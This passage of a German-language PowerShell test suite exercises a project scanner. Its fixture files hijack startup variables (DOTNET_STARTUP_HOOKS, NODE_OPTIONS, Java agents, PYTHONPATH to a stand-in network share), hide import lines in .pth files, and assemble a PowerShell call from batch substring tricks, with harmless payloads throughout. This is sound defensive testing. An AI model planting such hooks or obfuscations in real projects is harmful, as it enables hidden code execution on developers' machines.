        $netz = Get-TestProjekteFundName -Funde $w -Name 'profiles.Netz.environmentVariables.DOTNET_ADDITIONAL_DEPS'
        Assert-WaechterGleichExakt 'Hoch' ([string]$netz.Schwere) 'Bibliotheken aus dem Netzwerk'
        Assert-WaechterEnthaelt $netz.Indikatoren 'start-netzwerk' 'Indikator Netzwerk'
        Assert-WaechterGleich 2 $netz.Zeile 'Zeile Netz'
        $fremd = Get-TestProjekteFundName -Funde $w -Name 'profiles.Fremd.environmentVariables.DOTNET_ROOT'
        Assert-WaechterGleichExakt 'Mittel' ([string]$fremd.Schwere) 'Laufzeit ausserhalb des Projekts'
        Assert-WaechterEnthaelt $fremd.Indikatoren 'start-laufzeit' 'Indikator Laufzeit'
        Assert-WaechterEnthaelt $fremd.Indikatoren 'start-ausserhalb' 'Indikator ausserhalb'
        $node = Get-TestProjekteFundName -Funde $w -Name 'profiles.Node.environmentVariables.NODE_OPTIONS'
        Assert-WaechterGleichExakt 'Hoch' ([string]$node.Schwere) 'Node-Code im Wert'
        Assert-WaechterEnthaelt $node.Indikatoren 'node-vorladen-inline' 'Indikator Node-Code'
        $dbg = Get-TestProjekteFundName -Funde $w -Name 'profiles.Debug.environmentVariables.NODE_OPTIONS'
        Assert-WaechterGleichExakt 'Mittel' ([string]$dbg.Schwere) 'offener Debug-Anschluss'
        Assert-WaechterEnthaelt $dbg.Indikatoren 'node-inspect-offen' 'Indikator Debug-Anschluss'
        Assert-WaechterGleichExakt 'Startprofil oeffnet einen Debug-Anschluss (NODE_OPTIONS)' ([string]$dbg.Titel) 'Titel Debug'
        Assert-WaechterGleich 5 $dbg.Zeile 'Zeile Debug'
        $d = Get-TestProjekteFunde -Funde $scan.Funde -Pfad $dienst
        Assert-WaechterGleich 1 $d.Count ('launchSettings Dienst: ' + (Get-TestProjekteUebersicht -Funde $d))
        Assert-WaechterGleichExakt 'profiles.Dienst.environmentVariables.COR_PROFILER_PATH' ([string]$d[0].Name) 'Name Profiler'
        Assert-WaechterGleichExakt 'Hoch' ([string]$d[0].Schwere) 'Profiler im Benutzerordner'
        Assert-WaechterEnthaelt $d[0].Indikatoren 'start-profiler' 'Indikator Profiler'
        Assert-WaechterGleich 4 $d[0].Zeile 'Zeile Profiler'
        $l = Get-TestProjekteFunde -Funde $scan.Funde -Pfad $launch
        Assert-WaechterGleich 1 $l.Count ('launch.json: ' + (Get-TestProjekteUebersicht -Funde $l))
        Assert-WaechterGleichExakt 'configurations[0].env.NODE_OPTIONS' ([string]$l[0].Name) 'Name launch.json'
        Assert-WaechterGleichExakt 'VSCode-Aufgabe' ([string]$l[0].Kategorie) 'Kategorie launch.json'
        Assert-WaechterGleichExakt 'Hoch' ([string]$l[0].Schwere) 'Node-Skript unter /tmp'
        Assert-WaechterGleichExakt 'Startkonfiguration laedt fremden Code (NODE_OPTIONS)' ([string]$l[0].Titel) 'Titel launch.json'
        Assert-WaechterEnthaelt $l[0].Indikatoren 'node-vorladen' 'Indikator Node'
        Assert-WaechterGleich 9 $l[0].Zeile 'Zeile launch.json'
        $r = Invoke-WaechterProjektBereinigung -Fund (ConvertTo-TestProjekteBericht -Fund $hook) -Kontext $scan.Kontext -Bestaetigt
        Assert-WaechterGleich 'ok' $r.Ergebnis ('Bereinigung: ' + $r.Text)
        $json = ConvertFrom-Json -InputObject ([System.IO.File]::ReadAllText($start))
        Assert-WaechterGleichExakt 'Development' ([string]$json.profiles.App.environmentVariables.ASPNETCORE_ENVIRONMENT) 'andere Variable bleibt'
        Assert-WaechterGleichExakt 'Microsoft.AspNetCore.SpaProxy' ([string]$json.profiles.App.environmentVariables.ASPNETCORE_HOSTINGSTARTUPASSEMBLIES) 'SpaProxy bleibt'
        Assert-WaechterWahr ($null -eq $json.profiles.App.environmentVariables.DOTNET_STARTUP_HOOKS) 'Hook entfernt'
        Assert-WaechterGleichExakt 'tools\StartHook.dll' ([string]$json.profiles.Lokal.environmentVariables.DOTNET_STARTUP_HOOKS) 'Profil Lokal unveraendert'
        $nach = Invoke-TestProjekteScan -Umgebung $u
        $na = Get-TestProjekteFunde -Funde $nach.Funde -Pfad $start
        Assert-WaechterGleich 1 $na.Count ('Nachscan: nur noch Lokal: ' + (Get-TestProjekteUebersicht -Funde $na))
        Assert-WaechterGleichExakt 'profiles.Lokal.environmentVariables.DOTNET_STARTUP_HOOKS' ([string]$na[0].Name) 'Nachscan Name'
    } finally { Remove-WaechterTestOrdner -Pfad $u.Wurzel }
}

Register-WaechterTest -Gruppe 'Projekte' -Name 'Startvariablen (Hosting-Assembly, Java, Python, Ruby, Perl, PATH): Benutzer-/Temp-Ordner und Netzwerk gemeldet, Projektordner und Paketnamen still' -Skript {
    $u = New-TestProjekteUmgebung
    try {
        $bs = [string][char]92
        $start = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'Web\Properties\launchSettings.json' -Zeilen @(
            '{'
            '  "Profiles": {'
            '    "Spa": {'
            '      "commandName": "Project",'
            '      "environmentVariables": {'
            '        "ASPNETCORE_HOSTINGSTARTUPASSEMBLIES": "Microsoft.AspNetCore.SpaProxy",'
            '        "Path": "%PATH%;C:\\Program Files\\nodejs;D:\\tools\\bin"'
            '      }'
            '    },'
            '    "Extra": {'
            '      "commandName": "Project",'
            '      "EnvironmentVariables": {'
            '        "ASPNETCORE_HOSTINGSTARTUPASSEMBLIES": "Microsoft.AspNetCore.SpaProxy;Contoso.Telemetry",'
            '        "Path": "%LOCALAPPDATA%\\Temp\\bin;%PATH%"'
            '      }'
            '    }'
            '  }'
            '}'
        )
        $kodiert = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'Kodiert\Properties\launchSettings.json' -Zeilen @(
            ('{ "profiles": { "Kodiert": { "commandName": "Project", "environmentVariables": { "DOTNET_STARTUP_HOOK' + $bs + 'u0053": "%TEMP%\\h.dll" } } } }')
        )
        $perlCode = Join-WaechterTestText @('-Mstrict', ';print(1)')
        $launch = Write-TestProjekteDatei -Ordner $u.Projekt -Name '.vscode\launch.json' -Zeilen @(
            '{'
            '  "configurations": ['
            '    { "name": "Java", "type": "java", "request": "launch", "env": { "JAVA_TOOL_OPTIONS": "-Xmx1g -javaagent:${env:TEMP}/a.jar=x" } },'
            '    { "name": "JavaStill", "type": "java", "request": "launch", "env": { "JDK_JAVA_OPTIONS": "-agentlib:jdwp=transport=dt_socket,server=y,address=5005 \"-javaagent:C:\\Program Files\\Agent\\a.jar\"" } },'
            '    { "name": "JavaFremd", "type": "java", "request": "launch", "env": { "_JAVA_OPTIONS": "-agentpath:D:\\agents\\x.dll" } },'
            ('    { "name": "PerlCode", "type": "perl", "request": "launch", "env": { "PERL5OPT": "' + $perlCode + '" } },')
            '    { "name": "Pfad", "type": "node", "request": "launch", "env": { "PATH": "${env:PATH};${env:TEMP}\\bin" } }'
            '  ]'
            '}'
        )
        $skripte = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'Skripte\.vscode\launch.json' -Zeilen @(
            '{'
            '  "configurations": ['
            '    { "name": "Python", "type": "python", "request": "launch", "env": { "PYTHONPATH": "${workspaceFolder}/src;${env:PYTHONPATH};lib", "PYTHONSTARTUP": "${workspaceFolder}/tools/start.py" } },'
            '    { "name": "PythonFremd", "type": "python", "request": "launch", "env": { "PYTHONPATH": "${workspaceFolder}/src;\\\\files.example.invalid\\py", "PYTHONSTARTUP": "${userHome}/s.py" } },'
            '    { "name": "Ruby", "type": "ruby", "request": "launch", "env": { "RUBYOPT": "-rbundler/setup -w -I lib" } },'
            '    { "name": "RubyFremd", "type": "ruby", "request": "launch", "env": { "RUBYOPT": "-w -r${env:TEMP}/r.rb" } },'
            '    { "name": "Perl", "type": "perl", "request": "launch", "env": { "PERL5OPT": "-MDevel::Cover=-db,cover_db -Ilib -Mlib=lib" } },'
            '    { "name": "PerlFremd", "type": "perl", "request": "launch", "env": { "PERL5OPT": "-I%APPDATA%\\p -MFoo" } }'
            '  ]'
            '}'
        )
        $ws = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'Pruef.code-workspace' -Zeilen @(
            '{'
            '  "folders": [ { "path": "." } ],'
            '  "launch": {'
            '    "configurations": ['
            '      { "name": "Ws", "type": "node", "request": "launch", "env": { "NODE_OPTIONS": "--require ./tools/trace.js", "PYTHONPATH": "src", "JAVA_TOOL_OPTIONS": "-javaagent:${env:APPDATA}/j.jar" } }'
            '    ]'
            '  }'
            '}'
        )
        $scan = Invoke-TestProjekteScan -Umgebung $u
        Test-TestProjekteAlleGueltig -Funde $scan.Funde
        $a = Get-TestProjekteFunde -Funde $scan.Funde -Pfad $start
        Assert-WaechterGleich 2 $a.Count ('launchSettings Web: ' + (Get-TestProjekteUebersicht -Funde $a))
        $h = Get-TestProjekteFundName -Funde $a -Name 'Profiles.Extra.EnvironmentVariables.ASPNETCORE_HOSTINGSTARTUPASSEMBLIES'
        Assert-WaechterGleichExakt 'Niedrig' ([string]$h.Schwere) 'Hosting-Assembly ausser SpaProxy'
        Assert-WaechterGleichExakt 'Startprofil laedt beim Start zusaetzlichen Code (ASPNETCORE_HOSTINGSTARTUPASSEMBLIES)' ([string]$h.Titel) 'Titel Hosting'
        Assert-WaechterEnthaelt $h.Indikatoren 'start-hosting' 'Indikator Hosting'
        Assert-WaechterWahr (([string]$h.Beschreibung).IndexOf('"Contoso.Telemetry"', [System.StringComparison]::Ordinal) -ge 0) ('Beschreibung nennt die fremde Assembly: ' + $h.Beschreibung)
        Assert-WaechterGleich 13 $h.Zeile 'Zeile Hosting'
        $p = Get-TestProjekteFundName -Funde $a -Name 'Profiles.Extra.EnvironmentVariables.Path'
        Assert-WaechterGleichExakt 'Mittel' ([string]$p.Schwere) 'Temp-Ordner vorne in PATH'
        Assert-WaechterGleichExakt 'Startprofil sucht Programme in einem fremden Ordner (Path)' ([string]$p.Titel) 'Titel PATH'
        Assert-WaechterEnthaelt $p.Indikatoren 'start-suchpfad' 'Indikator Suchpfad'
        Assert-WaechterEnthaelt $p.Indikatoren 'start-benutzerpfad' 'Indikator Benutzerpfad'
        Assert-WaechterWahr (([string]$p.Beschreibung).IndexOf('zuerst im Ordner', [System.StringComparison]::Ordinal) -ge 0) ('vorne: ' + $p.Beschreibung)
        Assert-WaechterGleich 14 $p.Zeile 'Zeile PATH'
        $k = Get-TestProjekteFunde -Funde $scan.Funde -Pfad $kodiert
        Assert-WaechterGleich 1 $k.Count ('kodierter Schluessel: ' + (Get-TestProjekteUebersicht -Funde $k))
        Assert-WaechterGleichExakt 'profiles.Kodiert.environmentVariables.DOTNET_STARTUP_HOOKS' ([string]$k[0].Name) 'Name (dekodiert)'
        Assert-WaechterGleichExakt 'Hoch' ([string]$k[0].Schwere) 'Hook unter %TEMP%'
        $l = Get-TestProjekteFunde -Funde $scan.Funde -Pfad $launch
        Assert-WaechterGleich 4 $l.Count ('launch.json: ' + (Get-TestProjekteUebersicht -Funde $l))
        $ls = Get-TestProjekteFunde -Funde $scan.Funde -Pfad $skripte
        Assert-WaechterGleich 4 $ls.Count ('Skripte\launch.json: ' + (Get-TestProjekteUebersicht -Funde $ls))
        $erwartet = @(
            @($l, 'configurations[0].env.JAVA_TOOL_OPTIONS', 'Hoch', 3, 'java-agent'),
            @($l, 'configurations[2].env._JAVA_OPTIONS', 'Mittel', 5, 'start-ausserhalb'),
            @($l, 'configurations[3].env.PERL5OPT', 'Hoch', 6, 'perl-vorladen-inline'),
            @($l, 'configurations[4].env.PATH', 'Mittel', 7, 'start-suchpfad'),
            @($ls, 'configurations[1].env.PYTHONPATH', 'Hoch', 4, 'start-netzwerk'),
            @($ls, 'configurations[1].env.PYTHONSTARTUP', 'Hoch', 4, 'python-startdatei'),
            @($ls, 'configurations[3].env.RUBYOPT', 'Hoch', 6, 'ruby-vorladen'),
            @($ls, 'configurations[5].env.PERL5OPT', 'Hoch', 8, 'perl-suchordner')
        )
        foreach ($x in $erwartet) {
            $f = Get-TestProjekteFundName -Funde $x[0] -Name ([string]$x[1])
            Assert-WaechterGleichExakt ([string]$x[2]) ([string]$f.Schwere) ('Schwere ' + $x[1])
            Assert-WaechterGleich $x[3] $f.Zeile ('Zeile ' + $x[1])
            Assert-WaechterEnthaelt $f.Indikatoren ([string]$x[4]) ('Indikator ' + $x[1])
            Assert-WaechterGleichExakt 'VSCode-Aufgabe' ([string]$f.Kategorie) ('Kategorie ' + $x[1])
        }
        $pf = Get-TestProjekteFundName -Funde $l -Name 'configurations[4].env.PATH'
        Assert-WaechterWahr (([string]$pf.Beschreibung).IndexOf('auch im Ordner', [System.StringComparison]::Ordinal) -ge 0) ('angehaengt: ' + $pf.Beschreibung)
        $wf = Get-TestProjekteFunde -Funde $scan.Funde -Pfad $ws
        Assert-WaechterGleich 1 $wf.Count ('Arbeitsbereich: ' + (Get-TestProjekteUebersicht -Funde $wf))
        Assert-WaechterGleichExakt 'launch.configurations[0].env.JAVA_TOOL_OPTIONS' ([string]$wf[0].Name) 'Name Arbeitsbereich'
        Assert-WaechterGleichExakt 'Hoch' ([string]$wf[0].Schwere) 'Java-Agent unter ${env:APPDATA}'
        Assert-WaechterGleich 5 $wf[0].Zeile 'Zeile Arbeitsbereich'
        $wsD = @{ Pfad = 'D:\a\b\Proj\Proj.code-workspace' }
        Assert-TestProjekteText 'ausserhalb' ([string](Get-ProjektStartPfadOrt -Pfad 'D:\a\x\h.dll' -D $wsD)) '*.code-workspace: Projektmappe ist der Ordner ueber dem Ordner der Datei'
        Assert-TestProjekteText 'projekt' ([string](Get-ProjektStartPfadOrt -Pfad 'D:\a\b\Lib\h.dll' -D $wsD)) '*.code-workspace: Nachbarordner in der Projektmappe'
        Assert-TestProjekteText 'projekt' ([string](Get-ProjektStartPfadOrt -Pfad '${workspaceFolder}/lib/x.dll' -D $wsD)) 'workspaceFolder'
        Assert-TestProjekteText 'benutzer' ([string](Get-ProjektStartPfadOrt -Pfad '${env:TEMP}\x.dll' -D $wsD)) 'env:TEMP'
        Assert-TestProjekteText 'benutzer' ([string](Get-ProjektStartPfadOrt -Pfad '${userHome}/x.dll' -D $wsD)) 'userHome'
        Assert-TestProjekteText 'variable' ([string](Get-ProjektStartPfadOrt -Pfad '${env:WERKZEUGE}\x.dll' -D $wsD)) 'andere env-Variable'
        Assert-TestProjekteText 'variable' ([string](Get-ProjektStartPfadOrt -Pfad '${file}' -D $wsD)) 'andere VS-Code-Variable'
        Assert-TestProjekteText 'ausserhalb' ([string](Get-ProjektStartPfadOrt -Pfad 'D:\x\h.dll' -D @{ Pfad = 'D:\.vscode\launch.json' })) 'Projekt auf der Laufwerkswurzel: nicht das ganze Laufwerk'
        $r = Invoke-WaechterProjektBereinigung -Fund (ConvertTo-TestProjekteBericht -Fund $p) -Kontext $scan.Kontext -Bestaetigt
        Assert-WaechterGleich 'ok' $r.Ergebnis ('Bereinigung: ' + $r.Text)
        $json = ConvertFrom-Json -InputObject ([System.IO.File]::ReadAllText($start))
        Assert-WaechterWahr ($null -eq $json.Profiles.Extra.EnvironmentVariables.Path) 'PATH entfernt'
        Assert-WaechterGleichExakt 'Microsoft.AspNetCore.SpaProxy;Contoso.Telemetry' ([string]$json.Profiles.Extra.EnvironmentVariables.ASPNETCORE_HOSTINGSTARTUPASSEMBLIES) 'Hosting bleibt'
        $nach = Get-TestProjekteFunde -Funde (Invoke-TestProjekteScan -Umgebung $u).Funde -Pfad $start
        Assert-WaechterGleich 1 $nach.Count ('Nachscan: nur noch Hosting: ' + (Get-TestProjekteUebersicht -Funde $nach))
    } finally { Remove-WaechterTestOrdner -Pfad $u.Wurzel }
}

Register-WaechterTest -Gruppe 'Projekte' -Name 'Regex-Zeitlimit: eine abgelaufene Suche wird zum Elementfehler der Datei, nie still sauber (Find-ProjektVsCode wirft das Zeitlimit weiter); mit normaler Suche derselbe Fund' -Skript {
    $u = New-TestProjekteUmgebung
    $Mu = $script:ProjektMuster; if ($null -eq $Mu) { $Mu = Get-ProjektMuster }
    $alt = $Mu.JsonToken
    try {
        $tasks = Write-TestProjekteDatei -Ordner $u.Projekt -Name '.vscode\tasks.json' -Zeilen @(
            ('{ "version": "2.0.0", "tasks": [ { "label": "' + ('a' * 40) + '!", "command": "echo test", "runOptions": { "runOn": "folderOpen" } } ] }')
        )
        $Mu.JsonToken = New-WaechterRegex -Muster '(\w+\s?)+$' -Zeitlimit ([TimeSpan]::FromMilliseconds(30))
        $scan = $null
        try { $scan = Invoke-TestProjekteScan -Umgebung $u } finally { $Mu.JsonToken = $alt }
        Assert-WaechterGleich 0 (Get-TestProjekteFunde -Funde $scan.Funde -Pfad $tasks).Count 'kein Fund aus der abgebrochenen Datei'
        $gefunden = $false
        foreach ($e in (Get-WaechterElementFehlerTabelle -Kontext $scan.Kontext).Values) {
            if (([string]$e.Pruefung).StartsWith('Projektdatei pruefen', [System.StringComparison]::Ordinal) -and ([string]$e.Erster).IndexOf('tasks.json', [System.StringComparison]::OrdinalIgnoreCase) -ge 0) { $gefunden = $true }
        }
        Assert-WaechterWahr $gefunden 'Elementfehler fuer tasks.json (Datei nicht vollstaendig geprueft)'
        $nach = Invoke-TestProjekteScan -Umgebung $u
        $f = Get-TestProjekteFund -Funde $nach.Funde -Pfad $tasks -Kategorie 'VSCode-Aufgabe'
        Assert-WaechterGleichExakt 'Hoch' ([string]$f.Schwere) 'mit normaler Suche: Aufgabe beim Oeffnen des Ordners'
    } finally { $Mu.JsonToken = $alt; Remove-WaechterTestOrdner -Pfad $u.Wurzel }
}

Register-WaechterTest -Gruppe 'Projekte' -Name '.pth: import-Zeile Mittel, mit exec und b64decode oder versteckt Hoch; echtes UTF-16, Pfadzeilen und sauberer Editable-Finder still' -Skript {
    $u = New-TestProjekteUmgebung
    try {
        $q = Get-TestProjekteQa2Teile
        $haken = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'src\haken.pth' -Zeilen @($q.PyExec)
        $einfach = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'src\einfach.pth' -Zeilen @('../lib', 'import probe_modul')
        $trenner = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'src\trenner.pth' -Zeilen @(('../lib' + [char]0x0C + 'import probe_modul'))
        $binText = [string][char]0 + [string][char]0 + "`n" + $q.PyExec + "`n"
        $binaer = Write-TestProjekteBytes -Ordner $u.Projekt -Name 'src\binaer.pth' -Bytes ([System.Text.Encoding]::GetEncoding(28591).GetBytes($binText))
        $binU8 = [string][char]0 + "`n" + '../lib' + [string][char]0x2028 + 'import probe_modul' + "`n"
        $binaerU8 = Write-TestProjekteBytes -Ordner $u.Projekt -Name 'src\binaer-u8.pth' -Bytes ([System.Text.Encoding]::UTF8.GetBytes($binU8))
        $u16 = [System.Collections.Generic.List[byte]]::new()
        $u16.AddRange([byte[]]@(0xFF, 0xFE)); $u16.AddRange([System.Text.Encoding]::Unicode.GetBytes('import probe_modul' + "`r`n"))
        $utf16 = Write-TestProjekteBytes -Ordner $u.Projekt -Name 'src\utf16.pth' -Bytes $u16.ToArray()
        $bom = [System.Collections.Generic.List[byte]]::new()
        $bom.AddRange([byte[]]@(0xFF, 0xFE)); $bom.AddRange([System.Text.Encoding]::ASCII.GetBytes("`r`n" + 'import probe_modul' + "`r`n"))
        $bomPth = Write-TestProjekteBytes -Ordner $u.Projekt -Name 'src\bom.pth' -Bytes $bom.ToArray()
        $sp = '.venv\Lib\site-packages\'
        $edBoese = Write-TestProjekteDatei -Ordner $u.Projekt -Name ($sp + '__editable__.demo-1.0.pth') -Zeilen @('import __editable___demo_1_0_finder; __editable___demo_1_0_finder.install()')
        $finderBoese = Write-TestProjekteDatei -Ordner $u.Projekt -Name ($sp + '__editable___demo_1_0_finder.py') -Zeilen @('import sys', 'MAPPING = {}', $q.PyExec, 'def install():', '    pass')
        $edSauber = Write-TestProjekteDatei -Ordner $u.Projekt -Name ($sp + '__editable__.sauber-2.0.pth') -Zeilen @('import __editable___sauber_2_0_finder; __editable___sauber_2_0_finder.install()')
        $finderSauber = Write-TestProjekteDatei -Ordner $u.Projekt -Name ($sp + '__editable___sauber_2_0_finder.py') -Zeilen @('import sys', "MAPPING = {'sauber': 'C:\\projekte\\sauber'}", 'def install():', '    pass')
        $pfade = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'src\pfade.pth' -Zeilen @('../lib', './vendor', '# import probe_modul', ' import probe_modul', 'Import probe_modul')
        $null = Write-TestProjekteDatei -Ordner $u.Projekt -Name '.venv\pyvenv.cfg' -Zeilen @('home = C:\Python311')
        $shim = Write-TestProjekteDatei -Ordner $u.Projekt -Name '.venv\Lib\site-packages\distutils-precedence.pth' -Zeilen @("import os; var = 'SETUPTOOLS_USE_DISTUTILS'; enabled = os.environ.get(var, 'local') == 'local'; enabled and __import__('_distutils_hack').add_shim(); ")
        $boese = Write-TestProjekteDatei -Ordner $u.Projekt -Name '.venv\Lib\site-packages\boese.pth' -Zeilen @($q.PyExec)
        $vVersteckt = Write-TestProjekteDatei -Ordner $u.Projekt -Name '.venv\Lib\site-packages\versteckt.pth' -Zeilen @(('../x' + [char]0x0C + 'import probe_modul'))
        $vSchlicht = Write-TestProjekteDatei -Ordner $u.Projekt -Name '.venv\Lib\site-packages\schlicht.pth' -Zeilen @('import probe_modul')
        $daten = Write-TestProjekteDatei -Ordner $u.Projekt -Name '.venv\Lib\site-packages\paket\daten.pth' -Zeilen @($q.PyExec)
        $scan = Invoke-TestProjekteScan -Umgebung $u
        Test-TestProjekteAlleGueltig -Funde $scan.Funde
        $h = Get-TestProjekteFund -Funde $scan.Funde -Pfad $haken -Kategorie 'Python-Code'
        Assert-WaechterGleichExakt 'Hoch' $h.Schwere 'import-Zeile mit exec und b64decode'
        Assert-WaechterEnthaelt $h.Indikatoren 'python-pth' 'Indikator .pth (Common)'
        Assert-WaechterEnthaelt $h.Indikatoren 'py-exec' 'Indikator exec (Common)'
        Assert-WaechterEnthaelt $h.Indikatoren 'py-base64' 'Indikator base64 (Common)'
        $bf = Get-TestProjekteFund -Funde $scan.Funde -Pfad $bomPth -Kategorie 'Python-Code'
        Assert-WaechterGleichExakt 'Mittel' ([string]$bf.Schwere) 'FF FE mit import-Zeile dahinter: im Projektordner mindestens Mittel'
        Assert-WaechterGleich 2 $bf.Zeile 'Zeile hinter FF FE'
        Assert-WaechterGleichExakt 'import probe_modul' ([string]$bf.Wert) 'Wert: die Zeile, wie Python sie liest'
        Assert-WaechterGleichExakt 'Datei' ([string]$bf.Aktion.Typ) 'FF FE: ganze Datei in Quarantaene'
        Assert-WaechterWahr (([string]$bf.Beschreibung).Contains('UTF-16')) ('Beschreibung nennt die UTF-16-Kennung: ' + $bf.Beschreibung)
        $fb = Get-TestProjekteFund -Funde $scan.Funde -Pfad $finderBoese -Kategorie 'Python-Code'
        Assert-WaechterGleichExakt 'Hoch' ([string]$fb.Schwere) 'Finder mit exec und base64'
        Assert-WaechterEnthaelt $fb.Indikatoren 'python-pth-finder' 'Indikator Finder (Common)'
        Assert-WaechterGleichExakt 'Datei' ([string]$fb.Aktion.Typ) 'Finder: ganze Datei'
        Assert-WaechterGleichExakt ([string](Get-WaechterDateiHash -Pfad $finderBoese)) ([string]$fb.Daten.DateiHash) 'Hash des Finders'
        Assert-WaechterGleich 0 (Get-TestProjekteFunde -Funde $scan.Funde -Pfad $edBoese).Count 'Vorlagenzeile der Editable-Installation still'
        Assert-WaechterGleich 0 (Get-TestProjekteFunde -Funde $scan.Funde -Pfad $edSauber).Count 'Editable mit sauberem Finder: .pth still'
        Assert-WaechterGleich 0 (Get-TestProjekteFunde -Funde $scan.Funde -Pfad $finderSauber).Count 'sauberer Finder still'
        $e = Get-TestProjekteFund -Funde $scan.Funde -Pfad $einfach -Kategorie 'Python-Code'
        Assert-WaechterGleichExakt 'Mittel' $e.Schwere 'import-Zeile ohne Merkmale: mindestens Mittel'
        Assert-WaechterGleich 2 $e.Zeile 'Zeile'
        Assert-WaechterGleichExakt 'Zeilen' ([string]$e.Aktion.Methode) 'Methode'
        Assert-WaechterFalsch ([Array]::IndexOf([string[]]@($e.Indikatoren), 'pth-versteckte-zeile') -ge 0) 'normale Zeile nach CRLF ist nicht versteckt'
        $t = Get-TestProjekteFund -Funde $scan.Funde -Pfad $trenner -Kategorie 'Python-Code'
        Assert-WaechterGleichExakt 'import probe_modul' ([string]$t.Wert) 'Python trennt Zeilen auch am Seitenvorschub'
        Assert-WaechterGleichExakt 'Hoch' $t.Schwere 'import-Zeile hinter einem Seitenvorschub'
        Assert-WaechterEnthaelt $t.Indikatoren 'pth-versteckte-zeile' 'Indikator versteckte Zeile'
        Assert-WaechterGleich 1 $t.Zeile 'Zeile wie im Editor'
        $b = Get-TestProjekteFund -Funde $scan.Funde -Pfad $binaer -Kategorie 'Python-Code'
        Assert-WaechterGleichExakt 'Hoch' $b.Schwere 'Nullbytes tarnen die Datei nicht'
        Assert-WaechterGleich 2 $b.Zeile 'Zeile in der binaeren Datei'
        Assert-WaechterGleichExakt 'Datei' ([string]$b.Aktion.Typ) 'binaere .pth: ganze Datei in Quarantaene'
        $b8 = Get-TestProjekteFund -Funde $scan.Funde -Pfad $binaerU8 -Kategorie 'Python-Code'
        Assert-WaechterGleichExakt 'Hoch' $b8.Schwere 'Nullbytes und U+2028 (UTF-8)'
        Assert-WaechterEnthaelt $b8.Indikatoren 'pth-versteckte-zeile' 'Indikator versteckte Zeile (UTF-8 mit Nullbytes)'
        Assert-WaechterGleichExakt 'Datei' ([string]$b8.Aktion.Typ) 'binaere .pth (UTF-8): ganze Datei in Quarantaene'
        Assert-WaechterGleich 0 (Get-TestProjekteFunde -Funde $scan.Funde -Pfad $utf16).Count 'UTF-16: Python fuehrt keine Zeile aus'
        Assert-WaechterGleich 0 (Get-TestProjekteFunde -Funde $scan.Funde -Pfad $pfade).Count 'Pfadzeilen, Kommentar, Leerzeichen davor und Import gross: still'
        Assert-WaechterGleich 0 (Get-TestProjekteFunde -Funde $scan.Funde -Pfad $shim).Count 'Hilfszeile von setuptools in der Umgebung: still'
        $v = Get-TestProjekteFund -Funde $scan.Funde -Pfad $boese -Kategorie 'Python-Code'
        Assert-WaechterGleichExakt 'Hoch' $v.Schwere 'Umgebung mit Merkmalen'
        $vv = Get-TestProjekteFund -Funde $scan.Funde -Pfad $vVersteckt -Kategorie 'Python-Code'
        Assert-WaechterGleichExakt 'Hoch' $vv.Schwere 'Umgebung: versteckte import-Zeile'
        Assert-WaechterGleich 0 (Get-TestProjekteFunde -Funde $scan.Funde -Pfad $vSchlicht).Count 'Umgebung: import-Zeile ohne Merkmale still (pip legt solche Zeilen an)'
        Assert-WaechterGleich 0 (Get-TestProjekteFunde -Funde $scan.Funde -Pfad $daten).Count '.pth in einem Unterordner von site-packages liest Python nicht'
        $r = Invoke-WaechterProjektBereinigung -Fund (ConvertTo-TestProjekteBericht -Fund $e) -Kontext $scan.Kontext -Bestaetigt
        Assert-WaechterGleich 'ok' $r.Ergebnis ('Bereinigung: ' + $r.Text)
        Assert-TestProjekteText ('../lib' + "`r`n") ([System.IO.File]::ReadAllText($einfach)) 'nur die import-Zeile entfernt'
    } finally { Remove-WaechterTestOrdner -Pfad $u.Wurzel }
}

Register-WaechterTest -Gruppe 'Projekte' -Name 'Batch: %var:~x,y%-Teilstuecke aufgeloest (set, %COMSPEC%, negativer Versatz) und neu bewertet, ab 8 Teilstuecken Mittel; Datums- und Zeitstempel still' -Skript {
    $u = New-TestProjekteUmgebung
    try {
        $o = [System.StringComparison]::Ordinal
        $quelle = Join-WaechterTestText @('lehsrw', 'opc acdtuvb')
        $teile = ''
        foreach ($i in @(7, 6, 5, 1, 4, 3, 2, 1, 0, 0)) { $teile += '%q:~' + $i + ',1%' }
        $lauf = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'run.bat' -Zeilen @('@echo off', ('set "q=' + $quelle + '"'), ($teile + ' -c "Write-Output test"'), '%COMSPEC:~-7,3% /c echo test')
        $viele = ''
        foreach ($i in 1..8) { $viele += '%x:~' + $i + ',1%' }
        $ohne = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'viele.bat' -Zeilen @('@echo off', ($viele + ' test'))
        $sicherung = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'backup.bat' -Zeilen @('@echo off', 'setlocal', 'set "STAMP=%date:~-4,4%%date:~-7,2%%date:~-10,2%_%time:~0,2%%time:~3,2%"', 'set "STAMP=%STAMP: =0%"', 'robocopy "%USERPROFILE%\Documents" "D:\Backup\%STAMP%" /E', 'echo fertig')
        $stempel = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'stempel.bat' -Zeilen @('@echo off', 'set "S=%date:~6,4%-%date:~3,2%-%date:~0,2%_%time:~0,2%-%time:~3,2%-%time:~6,2%.%time:~9,2%-%date:~0,2%"', 'echo %S%')
        $scan = Invoke-TestProjekteScan -Umgebung $u
        Test-TestProjekteAlleGueltig -Funde $scan.Funde
        $f = Get-TestProjekteFund -Funde $scan.Funde -Pfad $lauf -Kategorie 'Skriptdatei'
        Assert-WaechterGleichExakt 'Mittel' $f.Schwere 'zusammengesetzter PowerShell-Aufruf'
        Assert-WaechterGleich 3 $f.Zeile 'angezeigt wird die Originalzeile'
        Assert-TestProjekteText ($teile + ' -c "Write-Output test"') ([string]$f.Wert) 'Wert = Originalzeile'
        Assert-WaechterEnthaelt $f.Indikatoren 'cmd-teilstuecke-zeile' 'ab 8 Teilstuecken'
        Assert-WaechterEnthaelt $f.Indikatoren 'powershell' 'aufgeloeste Zeile neu bewertet'
        $erklaert = 'Aufgeloest lautet sie: ' + (Join-WaechterTestText @('power', 'shell -c "Write-Output test"'))
        Assert-WaechterWahr ([string]$f.Beschreibung).Contains($erklaert) ('Erklaerung mit aufgeloester Zeile: ' + $f.Beschreibung)
